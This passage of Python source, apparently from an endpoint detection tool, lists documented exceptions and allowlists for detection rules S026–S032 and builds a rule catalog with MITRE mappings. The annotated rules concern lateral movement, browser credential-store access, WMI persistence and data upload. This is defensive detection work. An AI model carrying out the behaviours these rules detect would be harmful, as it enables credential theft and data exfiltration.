        "allowlist": ("Exact service name plus signed binary path/hash",
                      "Hosts in a maintenance window with a change ticket"),
    },
    "AEGIS-S026": {
        "exceptions": ("Documented renamed Windows test builds in lab images",
                       "Compatibility layers whose author is verified"),
        "allowlist": ("Exact process path and file hash for the renamed binary",
                      "Lab hosts excluded by site policy"),
    },
    "AEGIS-S027": {
        "exceptions": ("Accessibility or deployment scripts writing HKCU Classes from a signed tool",
                       "Red-team simulations covered by a canary rule"),
        "allowlist": ("Exact script path/hash and target registry key",
                      "Signed enterprise deployment tool on approved hosts"),
    },
    "AEGIS-S028": {
        "exceptions": ("Sanctioned jump-host administration via PsExec/WinRM",
                       "Patch orchestration targeting managed servers"),
        "allowlist": ("Exact tool hash, source host and target inventory",
                      "Admin account scoped to the management VLAN"),
    },
    "AEGIS-S029": {
        "exceptions": ("Approved browser profile backup/migration tool with signed binary",
                       "DFIR collection of browser stores by an analyst"),
        "allowlist": ("Exact backup tool path/hash and target profile path",
                      "Hosts with a documented profile-migration policy"),
    },
    "AEGIS-S030": {
        "exceptions": ("Monitoring agents using WMI temporary event consumers",
                       "Inventory tools querying WMI without creating subscriptions"),
        "allowlist": ("Exact monitoring agent hash and subscription namespace",
                      "Read-only WMI queries excluded by rule conditions"),
    },
    "AEGIS-S031": {
        "exceptions": ("Weekly backup scripts archiving user documents on a schedule",
                       "Signed archiver creating projects outside sensitive paths"),
        "allowlist": ("Exact backup script path/hash and archive destination",
                      "Hosts declared as encrypted backup workstations"),
    },
    "AEGIS-S032": {
        "exceptions": ("Sanctioned cloud backup upload from an approved tool",
                       "Developer uploads that do not touch sensitive paths"),
        "allowlist": ("Exact uploader path/hash and destination domain",
                      "Private/loopback destinations excluded by rule conditions"),
    },
    "custom": {
        "exceptions": ("No standard exceptions for custom rules"),
        "allowlist": ("No standard allowlist for custom rules"),
    },
}


def rule_exceptions(rule_id: str) -> tuple:
    """Eccezioni documentate della regola (stringhe leggibili per il SOC)."""
    notes = RULE_NOTES.get(rule_id or "custom", RULE_NOTES["custom"])
    return tuple(notes.get("exceptions", ()))


def rule_allowlist(rule_id: str) -> tuple:
    """Allowlist documentata della regola (stringhe leggibili per il SOC)."""
    notes = RULE_NOTES.get(rule_id or "custom", RULE_NOTES["custom"])
    return tuple(notes.get("allowlist", ()))


def rule_catalog() -> list[dict]:
    """Catalogo regole per la UI/differenzazione: ID, versione, confidenza,
    MITRE, eccezioni e allowlist. Nessuna logica di esecuzione qui."""
    out = []
    for s in STATIC_RULES:
        notes = RULE_NOTES.get(s.rule_id, {})
        exceptions = list(notes.get("exceptions", []))
        allowlist = list(notes.get("allowlist", []))
        sub_technique = s.sub_technique or s.mitre_technique
        conditions = list(s.conditions) or [
            f"process/event matches rule '{s.name}'", s.description,
        ]
        false_positive_notes = s.false_positive_notes or "; ".join(exceptions)
        test_cases = list(s.test_cases) or [
            f"positive: event matching {s.rule_id} ({s.name})",
            f"negative: benign event without {s.rule_id} indicators",
        ]
        out.append({
            # Campi canonici del catalogo.
            "id": s.rule_id,
            "rule_id": s.rule_id,
            "name": s.name,
            "version": s.version,
            "tactic": s.mitre_tactic,
            "tactic_id": s.mitre_tactic_id,
            "technique": s.mitre_technique,
            "technique_id": s.mitre_technique_id,
            "sub_technique": sub_technique,
            "severity": s.severity,
            "confidence": s.confidence,
            "conditions": conditions,
            "false_positive_notes": false_positive_notes,
            "test_cases": test_cases,
            # Alias retro-compatibili UI/API.
            "mitre_tactic_id": s.mitre_tactic_id,
            "mitre_tactic": s.mitre_tactic,
            "mitre_technique_id": s.mitre_technique_id,
            "mitre_technique": s.mitre_technique,
            "description": s.description,
            "exceptions": exceptions,
            "allowlist": allowlist,
        })
    return out
